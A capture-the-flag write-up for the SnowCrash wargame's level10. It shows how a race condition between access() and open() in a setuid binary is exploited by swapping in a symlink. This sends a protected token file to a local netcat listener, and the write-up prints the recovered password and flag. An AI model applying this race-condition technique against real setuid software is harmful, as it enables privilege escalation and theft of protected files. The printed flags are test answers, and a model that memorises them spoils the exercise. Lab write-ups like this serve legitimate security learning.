# Level10
```c
level10@SnowCrash:~$ ls -la
total 28
dr-xr-x---+ 1 level10 level10   140 Mar  6  2016 .
d--x--x--x  1 root    users     340 Aug 30  2015 ..
-r-x------  1 level10 level10   220 Apr  3  2012 .bash_logout
-r-x------  1 level10 level10  3518 Aug 30  2015 .bashrc
-rwsr-sr-x+ 1 flag10  level10 10817 Mar  5  2016 level10
-r-x------  1 level10 level10   675 Apr  3  2012 .profile
-rw-------  1 flag10  flag10     26 Mar  5  2016 token
```
```
level10@SnowCrash:~$ ./level10 
./level10 file host
	sends file to host if you have access to it
```
The binary requires 2 parameters, a file and a host.\
We try to send 'token' file to localhost:
```
level10@SnowCrash:~$ ./level10 token 127.0.0.1
You don't have access to token
```
We try with a test file:
```
level10@SnowCrash:~$ echo "test" > /tmp/a
level10@SnowCrash:~$ ./level10 /tmp/a 127.0.0.1
Connecting to 127.0.0.1:6969 .. Unable to connect to host 127.0.0.1
```
We need to use netcat in an other terminal
> Netcat can be used to transfer data from one host to another by creating a basic client/server model.
This works by setting the Netcat to listen on a specific port (using the -l option) on the receiving host and then establishing a regular TCP connection from the other host and sending the file over it.
```
level10@SnowCrash:~$ nc -lk 6969
```
We try again to send the file:
```
Connecting to 127.0.0.1:6969 .. Connected!
Sending file .. wrote file!
```
And in the other terminal we got this:
```
level10@SnowCrash:~$ nc -lk 6969
.*( )*.
test
```
We take a look at the binary to see how we could send the 'token':
```
level10@SnowCrash:~$ strings level10 
...
open
access
strerror
__libc_start_main
write
GLIBC_2.4
GLIBC_2.0
PTRh
UWVS
[^_]
%s file host
	sends file to host if you have access to it
Connecting to %s:6969 .. 
Unable to connect to host %s
.*( )*.
Unable to write banner to host %s
Connected!
Sending file .. 
Damn. Unable to open file
Unable to read from file: %s
wrote file!
You don't have access to %s
...
```
We see that it uses 'access' and 'open'. In the man page of 'access' we can see this:
> Warning: Using access() to check if a user is authorized to, for example, open a file before actually doing so using open(2) creates a security hole, because the user might exploit the short time interval between checking and opening the file to manipulate it. For this reason, the use of this system call should be avoided.

We can exploit this security hole. It is a race condition, when doing 'access' to check the permissions and 'open' after it, there is a small time where the file may have changed. So we write 2 scripts. The first one will create 2 false files in which we got the right permissions, and in a loop we will create a symbolic link with the token file to exploit the security hole of access. in the other script we will perform a loop in which we will execute the binary with our false file we owned.

In our first terminal:
```
level10@SnowCrash:~$ chmod +x /tmp/link.sh
level10@SnowCrash:~$ /./tmp/link.sh
```

In our second terminal:
```
level10@SnowCrash:~$ chmod +x /tmp/script.sh
level10@SnowCrash:~$ /./tmp/script.sh
...
You don't have access to /tmp/test
Connecting to 127.0.0.1:6969 .. Connected!
Sending file .. wrote file!
You don't have access to /tmp/test
...
```

And in our third terminal with 'netcat':
```
.*( )*.
woupa2yuojeeaaed06riuj63c
```
Here is our password to flag10:
```
level10@SnowCrash:~$ su flag10
Password: 
Don't forget to launch getflag !
flag10@SnowCrash:~$ getflag
Check flag.Here is your token : feulo4b72j7edeahuete3no7c
```